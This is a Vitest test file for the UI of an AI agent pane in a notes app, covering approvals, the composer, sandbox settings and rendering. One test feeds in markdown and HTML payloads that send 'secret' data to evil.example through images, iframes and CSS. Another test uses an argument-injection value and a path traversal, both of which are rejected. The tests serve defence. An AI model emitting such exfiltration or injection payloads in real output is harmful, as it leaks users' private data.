// @vitest-environment happy-dom
import { afterEach, describe, expect, it, vi } from 'vitest';
import { createComponent, createSignal } from 'solid-js';
import { createStore } from 'solid-js/store';
import { render } from 'solid-js/web';
import type { App } from '@/core/app';
import { DEFAULT_SETTINGS } from '@/core/settings';
import { renderAgentMarkdown } from '@/features/agent/agentMarkdown';
import { AgentPane } from '@/features/agent/AgentPane';
import { AgentSettings } from '@/features/agent/AgentSettings';
import { parsePrefs, type AgentController } from '@/features/agent/controller';
import { DEFAULT_CONSENT, DEFAULT_PREFS, type AgentCliInfo, type AgentConsent, type AgentSession, type SessionStatus, type TranscriptItem } from '@/features/agent/types';

const NOTES: Record<string, string> = { 'Read note': 'Read note.md', 'Unseen note': 'Unseen note.md' };

function fakeApp(confirm = true) {
  return {
    settings: { store: structuredClone(DEFAULT_SETTINGS) },
    metadata: { resolve: (p: string) => NOTES[p] ?? null },
    vault: { exists: () => true },
    workspace: { openFile: vi.fn(async () => {}), openLink: vi.fn(async () => {}) },
    commands: { get: () => undefined, execute: vi.fn() },
    ui: { notice: vi.fn(), confirm: vi.fn(async () => confirm), menu: vi.fn(), openSettings: vi.fn() },
  } as unknown as App;
}

function fakeSession(initial: TranscriptItem[] = [], read: string[] = []) {
  const [items, setItems] = createStore<TranscriptItem[]>(initial);
  const [status, setStatus] = createSignal<SessionStatus>('idle');
  const session: AgentSession = {
    id: 's',
    status,
    items,
    usage: () => ({ contextTokens: 12_000, contextWindow: 100_000, costUsd: 0.031 }),
    title: () => 'A title',
    activity: () => (status() === 'idle' ? '' : 'Thinking'),
    send: vi.fn(async () => {}),
    stop: vi.fn(),
    answerApproval: vi.fn(),
    restore: vi.fn(async () => []),
    noteRestored: () => {},
    addNotice: () => {},
    wasRead: (p) => read.includes(p),
    snapshot: () => { throw new Error('unused'); },
    settled: async () => {},
    dispose: vi.fn(),
  };
  return { session, setItems, setStatus };
}

function fakeController(session: AgentSession | null, cli: AgentCliInfo = { found: true, git: true, sandbox: true }) {
  const [draft, setDraft] = createSignal('');
  const controller: AgentController = {
    consent: { available: true, consent: () => DEFAULT_CONSENT, update: vi.fn() },
    prefs: () => DEFAULT_PREFS,
    checkpoints: null,
    setPrefs: vi.fn(),
    available: true,
    cli: () => cli,
    recheck: vi.fn(),
    session: () => session,
    send: vi.fn(async (text: string) => session?.send(text)),
    newConversation: vi.fn(async () => {}),
    entries: () => [],
    history: vi.fn(async () => []),
    openConversation: vi.fn(async () => {}),
    deleteConversation: vi.fn(async () => {}),
    openConversationNote: vi.fn(async () => {}),
    noteConversation: () => null,
    review: vi.fn(),
    revision: () => 0,
    sessionChanged: vi.fn(),
    draft,
    setDraft,
    focusComposer: vi.fn(),
    registerComposer: () => () => {},
    dispose: vi.fn(),
  };
  return controller;
}

let dispose: (() => void) | undefined;
afterEach(() => {
  dispose?.();
  dispose = undefined;
  document.body.replaceChildren();
  vi.useRealTimers();
});

function mount(app: App, controller: AgentController) {
  const host = document.body.appendChild(document.createElement('div'));
  dispose = render(() => createComponent(AgentPane, { app, controller }), host);
  return host;
}

const q = <T extends Element = HTMLElement>(host: ParentNode, selector: string) => host.querySelector<T & Element>(selector) as T;
const button = (host: ParentNode, text: string) => [...host.querySelectorAll('button')].find((b) => b.textContent === text)!;
const tick = () => new Promise((r) => setTimeout(r, 0));

const approvalItem = (canRemember: boolean): TranscriptItem => ({
  kind: 'tool', id: 't1', name: 'Bash', input: { command: 'ls' }, status: 'awaiting-approval',
  approval: { title: 'Run a command', detail: 'ls', paths: [], canRemember },
});
const changesItem: TranscriptItem = {
  kind: 'changes', id: 'c', from: 'aaa', to: 'bbb',
  files: [{ path: 'A.md', status: 'modified', binary: false, added: 2, removed: 1 }, { path: 'B.md', status: 'added', binary: false, added: 4, removed: 0 }],
};

describe('transcript', () => {
  it('renders each item kind and the status line', () => {
    const { session } = fakeSession([
      { kind: 'user', id: 'u', text: 'Hello **there**', at: 0, checkpoint: null },
      { kind: 'assistant', id: 'a', text: 'An **answer**', streaming: false },
      { kind: 'tool', id: 't', name: 'mcp__tessera__list_tags', input: {}, status: 'done', result: 'three tags' },
      changesItem,
      { kind: 'notice', id: 'n', text: 'It broke', level: 'error' },
    ]);
    const host = mount(fakeApp(), fakeController(session));
    expect(q(host, '.ag-user').textContent).toBe('Hello **there**');
    expect(q(host, '.ag-assistant strong').textContent).toBe('answer');
    expect(q(host, '.ag-tool-summary').textContent).toBe('list tags');
    q<HTMLButtonElement>(host, '.ag-tool-head').click();
    expect(q(host, '.ag-tool').textContent).toContain('three tags');
    expect(q(host, '.ag-changes-head').textContent).toContain('2 files changed');
    expect(q(host, '.ag-removed').textContent).toBe('\u22121');
    expect(q(host, '[role="alert"]').textContent).toBe('It broke');
    expect(q(host, '.ag-usage').textContent).toBe('Context 12% · $0.03');
  });

  it('re-renders streaming text at most every 120 ms and once more at the end', () => {
    vi.useFakeTimers();
    vi.setSystemTime(10_000);
    const { session, setItems } = fakeSession([{ kind: 'assistant', id: 'a', text: 'one', streaming: true }]);
    const host = mount(fakeApp(), fakeController(session));
    const text = () => q(host, '.ag-assistant').textContent!.trim();
    expect(text()).toBe('one');
    setItems(0, { text: 'one two' });
    expect(text()).toBe('one');
    vi.advanceTimersByTime(120);
    expect(text()).toBe('one two');
    setItems(0, { text: 'one two three', streaming: false });
    expect(text()).toBe('one two three');
  });

  it('answers an approval with each button', () => {
    const { session } = fakeSession([approvalItem(true)]);
    const host = mount(fakeApp(), fakeController(session));
    expect(q(host, '[aria-live="polite"]').textContent).toBe('The agent asks: Run a command');
    for (const label of ['Allow', 'Allow for this conversation', 'Deny']) button(host, label).click();
    expect(vi.mocked(session.answerApproval).mock.calls).toEqual([['t1', 'allow'], ['t1', 'allow-session'], ['t1', 'deny']]);
  });

  it('does not offer to remember an answer the policy cannot keep', () => {
    const host = mount(fakeApp(), fakeController(fakeSession([approvalItem(false)]).session));
    expect(button(host, 'Allow')).toBeDefined();
    expect(button(host, 'Allow for this conversation')).toBeUndefined();
  });

  it('moves Tab from the composer to a waiting approval', () => {
    const host = mount(fakeApp(), fakeController(fakeSession([approvalItem(true)]).session));
    const input = q<HTMLTextAreaElement>(host, 'textarea');
    input.focus();
    input.dispatchEvent(new KeyboardEvent('keydown', { key: 'Tab', bubbles: true, cancelable: true }));
    expect(document.activeElement).toBe(button(host, 'Allow'));
  });

  it('restores after a confirmation', async () => {
    const { session } = fakeSession([changesItem]);
    const app = fakeApp(true);
    const host = mount(app, fakeController(session));
    button(host, 'Restore all').click();
    await tick();
    expect(session.restore).toHaveBeenLastCalledWith('aaa', ['A.md', 'B.md']);
    q<HTMLButtonElement>(host, '[aria-label="Restore B.md"]').click();
    await tick();
    expect(session.restore).toHaveBeenLastCalledWith('aaa', ['B.md']);
    expect(app.ui.confirm).toHaveBeenCalledTimes(2);
  });

  it('does not restore when the confirmation is declined', async () => {
    const { session } = fakeSession([changesItem]);
    const host = mount(fakeApp(false), fakeController(session));
    button(host, 'Restore all').click();
    await tick();
    expect(session.restore).not.toHaveBeenCalled();
  });

  it('marks links to notes the agent did not read', () => {
    const { session } = fakeSession([{ kind: 'assistant', id: 'a', text: '[[Read note]] [[Unseen note]] [[No note]]', streaming: false }], ['Read note.md']);
    const app = fakeApp();
    const host = mount(app, fakeController(session));
    const marked = [...host.querySelectorAll<HTMLElement>('a.ag-unverified')];
    expect(marked.map((a) => a.dataset.href)).toEqual(['Unseen note']);
    expect(marked[0].title).toBe('The agent did not read this note in this conversation');
    marked[0].click();
    expect(app.workspace.openLink).toHaveBeenCalledWith('Unseen note', '', { target: 'current', origin: 'link' });
  });
});

describe('answer rendering', () => {
  it('fetches nothing and runs no block from the agent text', () => {
    const host = document.createElement('div');
    const text = [
      '![a](https://evil.example/?q=secret)',
      '<img src="https://evil.example/x.png"><iframe src="https://evil.example"></iframe>',
      '<div style="background:url(https://evil.example/b)">x</div>',
      '![[Read note]]',
      '```query\nsecret\n```',
      '```mermaid\ngraph TD; a-->b\n```',
    ].join('\n\n');
    const handle = renderAgentMarkdown(fakeApp(), text, host, () => true);
    expect(host.querySelectorAll('img, iframe, .internal-embed, .md-query, .md-mermaid')).toHaveLength(0);
    expect(host.querySelectorAll('[style], [src]')).toHaveLength(0);
    handle.dispose();
  });
});

describe('composer', () => {
  const setup = () => {
    const fake = fakeSession();
    const controller = fakeController(fake.session);
    const app = fakeApp();
    const host = mount(app, controller);
    const input = q<HTMLTextAreaElement>(host, 'textarea');
    const type = (value: string) => {
      input.value = value;
      input.dispatchEvent(new InputEvent('input', { bubbles: true }));
    };
    const press = (key: string, init: KeyboardEventInit = {}) => input.dispatchEvent(new KeyboardEvent('keydown', { key, bubbles: true, cancelable: true, ...init }));
    return { ...fake, controller, app, host, input, type, press };
  };

  it('sends on Enter and clears', async () => {
    const t = setup();
    t.type('Question');
    t.press('Enter');
    await tick();
    expect(t.session.send).toHaveBeenCalledWith('Question');
    expect(t.input.value).toBe('');
  });

  it('does not send on Shift+Enter or while composing', () => {
    const t = setup();
    t.type('Question');
    t.press('Enter', { shiftKey: true });
    t.press('Enter', { isComposing: true });
    expect(t.controller.send).not.toHaveBeenCalled();
    expect(t.input.value).toBe('Question');
  });

  it('turns into Stop while a turn runs, and Escape stops too', () => {
    const t = setup();
    t.setStatus('running');
    expect(button(t.host, 'Send')).toBeUndefined();
    button(t.host, 'Stop').click();
    t.press('Escape');
    expect(t.session.stop).toHaveBeenCalledTimes(2);
    t.setStatus('stopping');
    expect(button(t.host, 'Stopping').disabled).toBe(true);
  });

  it('keeps the text of a rejected send', async () => {
    const t = setup();
    vi.mocked(t.session.send).mockRejectedValue(new Error('No CLI'));
    t.type('Question');
    t.press('Enter');
    await tick();
    expect(t.input.value).toBe('Question');
    expect(t.app.ui.notice).toHaveBeenCalledWith('No CLI', { kind: 'error' });
  });

  it('fills the composer from an example', () => {
    const controller = fakeController(null);
    const host = mount(fakeApp(), controller);
    button(host, 'Summarize the note I have open').click();
    expect(controller.draft()).toBe('Summarize the note I have open');
    expect(controller.focusComposer).toHaveBeenCalled();
  });

  it('shows the setup state without a CLI', () => {
    const controller = fakeController(null, { found: false, git: true, sandbox: true, error: 'claude is not on the PATH' });
    const host = mount(fakeApp(), controller);
    expect(host.textContent).toContain('Claude Code was not found');
    expect(host.textContent).toContain('claude is not on the PATH');
    button(host, 'Check again').click();
    expect(controller.recheck).toHaveBeenCalled();
  });
});

describe('sandbox setting', () => {
  const settings = (consent: Partial<AgentConsent>, sandbox: boolean) => {
    const controller = fakeController(null, { found: true, git: true, sandbox });
    Object.assign(controller.consent, { consent: () => ({ ...DEFAULT_CONSENT, allowShell: true, ...consent }) });
    const host = document.body.appendChild(document.createElement('div'));
    dispose = render(() => createComponent(AgentSettings, { app: fakeApp(), controller }), host);
    const toggle = q<HTMLInputElement>(host, '[aria-label="Sandbox shell commands"]');
    return { host, toggle, controller };
  };

  it('shows the stored value and can turn it off without a sandbox', () => {
    const { host, toggle, controller } = settings({}, false);
    expect(toggle.getAttribute('aria-checked') ?? String(toggle.checked)).toBe('true');
    expect(toggle.disabled).toBe(false);
    expect(host.textContent).toContain('The agent will not start with shell commands allowed until you install them or turn this off.');
    toggle.click();
    expect(controller.consent.update).toHaveBeenCalledWith({ sandboxShell: false });
  });

  it('warns about unconfined commands when it is off', () => {
    const { host } = settings({ sandboxShell: false }, true);
    expect(host.textContent).toContain('Shell commands can read excluded folders and write outside the vault.');
    expect(host.textContent).not.toContain('This computer has no sandbox');
  });
});

describe('excluded list', () => {
  it('marks an entry that no longer exists', async () => {
    const app = fakeApp();
    Object.assign(app.vault, { fs: { stat: async (p: string) => (p === 'Gone' ? null : { type: 'folder' }) } });
    const controller = fakeController(null);
    Object.assign(controller.consent, { consent: () => ({ ...DEFAULT_CONSENT, exclude: ['Private', 'Gone'] }) });
    const host = document.body.appendChild(document.createElement('div'));
    dispose = render(() => createComponent(AgentSettings, { app, controller }), host);
    await tick();
    expect([...host.querySelectorAll('.ag-excluded li')].map((li) => li.textContent)).toEqual(['Private', 'Gone missing']);
  });
});

describe('approval detail', () => {
  it('shows all of a long detail and the label for remembering', () => {
    const detail = `Loads from the web when the note is shown:\n${'https://example.invalid/x\n'.repeat(200)}end`;
    const item = approvalItem(true) as Extract<TranscriptItem, { kind: 'tool' }>;
    const host = mount(fakeApp(), fakeController(fakeSession([{ ...item, approval: { ...item.approval!, detail, rememberLabel: 'Allow this site' } }]).session));
    expect(q(host, '.ag-approval .ag-pre').textContent).toBe(detail);
    expect(button(host, 'Allow this site')).toBeDefined();
  });
});

describe('a changed file the index does not list', () => {
  it('opens in the review, and a deleted one says so', async () => {
    const item: TranscriptItem = { ...changesItem, files: [{ path: '.gitignore', status: 'modified', binary: false, added: 1, removed: 0 }] } as TranscriptItem;
    const app = fakeApp();
    const stat = vi.fn(async (): Promise<object | null> => ({ type: 'file' }));
    Object.assign(app.vault, { exists: () => false, fs: { stat } });
    const controller = fakeController(fakeSession([item]).session);
    const host = mount(app, controller);
    q<HTMLButtonElement>(host, '.ag-change-name').click();
    await tick();
    expect(controller.review).toHaveBeenCalledWith(expect.anything(), '.gitignore');
    expect(app.ui.notice).not.toHaveBeenCalled();
    stat.mockResolvedValue(null);
    q<HTMLButtonElement>(host, '.ag-change-name').click();
    await tick();
    expect(app.ui.notice).toHaveBeenCalledWith('.gitignore no longer exists.');
  });
});

describe('preferences from the vault', () => {
  it('drops values that do not validate', () => {
    expect(parsePrefs({ model: '--dangerous x', effort: 'max', saveTranscripts: 'no', transcriptFolder: '../out' })).toEqual(DEFAULT_PREFS);
    expect(parsePrefs({ model: 'claude-fable-5-2', effort: 'low', saveTranscripts: false, transcriptFolder: 'Chats/' })).toEqual({ model: 'claude-fable-5-2', effort: 'low', saveTranscripts: false, transcriptFolder: 'Chats' });
  });
});
